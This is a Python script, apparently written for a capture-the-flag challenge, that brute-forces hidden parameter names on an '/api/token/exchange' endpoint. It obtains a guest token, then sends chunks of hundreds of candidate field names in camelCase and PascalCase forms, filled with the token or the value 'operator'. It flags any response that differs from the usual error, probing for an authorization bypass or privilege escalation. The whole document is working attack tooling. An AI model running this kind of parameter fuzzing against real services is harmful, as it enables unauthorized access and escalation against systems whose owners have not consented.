#!/usr/bin/env python3
"""Chunked camelCase/PascalCase all-field shotguns on /api/token/exchange."""
import sys, json, re, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def camel(s):
    parts = re.split(r'[_\-\s]+', s)
    if not parts: return s
    return parts[0].lower() + ''.join(p[:1].upper() + p[1:] for p in parts[1:] if p)
def pascal(s):
    c = camel(s); return c[:1].upper() + c[1:]

TOKENISH = re.compile(r"(tok|token|jwt|assert|cred|code|ticket|secret|bearer|auth|sig|pass|key)", re.I)
COMMON = ["guest_token","token","guestToken","tokenHolder","subject_token","subjectToken","access_token",
          "accessToken","id_token","idToken","operator_token","operatorToken","jwt","assertion","credential",
          "code","secret","key","api_key","apiKey","auth","authorization"]

def main():
    base = json.load(open('/home/thinh/ctf/bypassctf/scratch/73/exchange_field_cands.json'))
    cands = set()
    for b in base:
        cands.add(b); cands.add(camel(b)); cands.add(pascal(b))
    cands.update(COMMON)
    cands.discard("")
    others = sorted(cands - set(COMMON))
    st, hd, b = gw.http_post_json("/api/session", {}); tok = json.loads(b)["guest_token"]
    time.sleep(0.8)
    print("cands", len(cands), "others", len(others), flush=True)
    CH = 500
    for mode in ["alltok", "heur"]:
        for ci in range(0, len(others), CH):
            chunk = others[ci:ci+CH]
            body = {}
            for f in COMMON:
                body[f] = tok if (mode == "alltok" or TOKENISH.search(f)) else "operator"
            for f in chunk:
                body[f] = tok if (mode == "alltok" or TOKENISH.search(f)) else "operator"
            st, hd, b = gw.http_post_json("/api/token/exchange", body, timeout=30)
            ok = (st == 400 and b.strip() == b'{"error":"bad request"}')
            print(mode, "chunk", ci, "n", len(body), "=>", st, "same" if ok else ("DIFF " + repr(b[:200])), flush=True)
            time.sleep(1.0)
    print("DONE", flush=True)

if __name__ == '__main__':
    main()
